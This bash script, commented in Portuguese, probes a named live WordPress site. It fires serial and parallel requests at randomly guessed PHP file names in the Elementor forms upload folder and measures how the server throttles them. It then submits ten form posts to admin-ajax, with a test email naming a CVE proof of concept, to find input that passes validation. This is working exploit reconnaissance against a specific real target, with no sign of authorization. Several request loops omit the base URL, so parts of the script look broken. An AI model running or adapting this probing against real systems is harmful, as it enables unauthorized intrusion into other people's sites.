#!/usr/bin/env bash
# diag2 - duas perguntas:
#  (1) por que HEAD via xargs volta 000 instantaneo (P4/P8/P64) se HEAD serial funciona?
#      => isola: controles T0 / serial T1,T8 / xargs P1 T2 / xargs P8 T3 / --http1.1 T4 / GET T5 / curl -Z T6
#  (2) qual valor de phone passa na validacao do field_15bd7d3? (10 candidatos, scalars-only)
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
AJAX="$BASE/wp-admin/admin-ajax.php"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg2"; mkdir -p "$OUT"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/diag2.log"; }

count(){ local n c200 c404 c000 c429 c403 c5xx
  n=$(wc -l < "$1")
  c200=$(awk '$1=="200"' "$1" | wc -l); c404=$(awk '$1=="404"' "$1" | wc -l)
  c000=$(awk '$1=="000"' "$1" | wc -l); c429=$(awk '$1=="429"' "$1" | wc -l)
  c403=$(awk '$1=="403"' "$1" | wc -l); c5xx=$(awk '$1 ~ /^5/' "$1" | wc -l)
  echo "n=$n 200=$c200 404=$c404 r000=$c000 r429=$c429 r403=$c403 r5xx=$c5xx oth=$(( n - c200 - c404 - c000 - c429 - c403 - c5xx ))"
}

log "=== DIAG2 START ==="
log "--- T0 controles (HEAD serial, mesmo job) ---"
c1=$(curl -s -o /dev/null --head --max-time 15 --connect-timeout 6 -A "$UA" -w '%{http_code}\n' "${FORMS}index.php/")
c2=$(curl -s -o /dev/null --head --max-time 15 --connect-timeout 6 -A "$UA" -w '%{http_code}\n' "${FORMS}deadbeef0.php/")
c3=$(curl -s -o /dev/null --max-time 15 --connect-timeout 6 -A "$UA" "$BASE/")
log "T0 index.php/ HEAD=$c1 | deadbeef0.php/ HEAD=$c2 | home GET=$c3"

log "--- T1 HEAD serial x8 ---"
: > "$OUT/u.txt"
for ((i=0;i<8;i++)); do printf '%s%05x.php/\n' "6b17beec" $(( RANDOM % 1000000 )) >> "$OUT/u.txt"; done
: > "$OUT/r.txt"
while read -r u; do c=$(curl -s -o /dev/null --head --max-time 15 --connect-timeout 6 -A "$UA" -w '%{http_code}\n' "$u"); echo "$c" >> "$OUT/r.txt"; done < "$OUT/u.txt"
log "T1 $(count "$OUT/r.txt")"

log "--- T2 xargs P1 HEAD x8 ---"
xargs -a "$OUT/u.txt" -n 1 -P 1 curl -s -o /dev/null --head --max-time 15 --connect-timeout 6 -A "$UA" -w '%{http_code}\n' > "$OUT/r.txt" 2>/dev/null
log "T2 $(count "$OUT/r.txt")"

log "--- T3 xargs P8 HEAD x24 ---"
: > "$OUT/u.txt"
for ((i=0;i<24;i++)); do printf '%s%05x.php/\n' "6b17beec" $(( RANDOM % 1000000 )) >> "$OUT/u.txt"; done
xargs -a "$OUT/u.txt" -n 1 -P 8 curl -s -o /dev/null --head --max-time 15 --connect-timeout 6 -A "$UA" -w '%{http_code}\n' > "$OUT/r.txt" 2>/dev/null
log "T3 $(count "$OUT/r.txt")"

log "--- T4 xargs P8 HEAD --http1.1 x24 ---"
xargs -a "$OUT/u.txt" -n 1 -P 8 curl -s -o /dev/null --http1.1 --head --max-time 15 --connect-timeout 6 -A "$UA" -w '%{http_code}\n' > "$OUT/r.txt" 2>/dev/null
log "T4 $(count "$OUT/r.txt")"

log "--- T5 xargs P8 GET range x24 ---"
xargs -a "$OUT/u.txt" -n 1 -P 8 curl -s -o /dev/null -w '%{http_code}\n' -r 0-299 --compressed --max-time 15 --connect-timeout 6 -A "$UA" > "$OUT/r.txt" 2>/dev/null
log "T5 $(count "$OUT/r.txt")"

log "--- T6 curl -Z --parallel-max 8 x24 (1 processo multi, reuso de conexao) ---"
: > "$OUT/k.cfg"
while read -r u; do printf 'url = "%s"\n' "${FORMS}${u}" >> "$OUT/k.cfg"; done < "$OUT/u.txt"
curl -s -Z --parallel-max 8 --head --max-time 15 --connect-timeout 6 -A "$UA" -K "$OUT/k.cfg" -o /dev/null -w '%{http_code}\n' > "$OUT/r.txt" 2>/dev/null
log "T6 $(count "$OUT/r.txt")"

log "--- T7 phones (scalars-only: quem passa field_15bd7d3?) ---"
try_phone(){
  local label="$1" val="$2" code body
  code=$(curl -s --max-time 60 -A "$UA" -o "$OUT/p.txt" -w '%{http_code}' -X POST "$AJAX" \
    -F action=elementor_pro_forms_send_form \
    -F post_id=47 -F form_id=29ea748 -F queried_id=47 \
    -F "referer_title=Contato - Rota Verde Goias" \
    -F "form_fields[name]=Teste de Seguranca" \
    -F "form_fields[email]=poc-cve-2026-32475@example.com.br" \
    -F "form_fields[message]=diag2 phone probe" \
    -F "form_fields[assunto_ouvidoria]=Elogio" \
    -F "form_fields[tipo_pessoa]=Pessoa fisica" \
    -F "form_fields[field_1c798fe]=12.345.678/0001-90" \
    -F "form_fields[field_9860879]=12.345.678/0001-90" \
    -F "form_fields[field_15bd7d3]=$val")
  body="$(tr '\n' ' ' < "$OUT/p.txt" | head -c 200)"
  log "T7[$label] phone='$val' => http=$code :: $body"
}
try_phone "mask"    "(62)99999-9999"
try_phone "space"   "62 99999-9999"
try_phone "dash"    "62-99999-9999"
try_phone "dot"     "62.99999-9999"
try_phone "spmask"  "(62) 99999-9999"
try_phone "d10"     "6299999999"
try_phone "d9"      "999999999"
try_phone "e164"    "+5562999999999"
try_phone "brfmt"   "+55 62 99999-9999"
try_phone "d11"     "62999999999"

log "--- T8 HEAD serial x8 (repete T1: variacao por minuto?) ---"
: > "$OUT/r.txt"
head -8 "$OUT/u.txt" | while read -r u; do c=$(curl -s -o /dev/null --head --max-time 15 --connect-timeout 6 -A "$UA" -w '%{http_code}\n' "$u"); echo "$c" >> "$OUT/r.txt"; done
log "T8 $(count "$OUT/r.txt")"
log "=== DIAG2 END ==="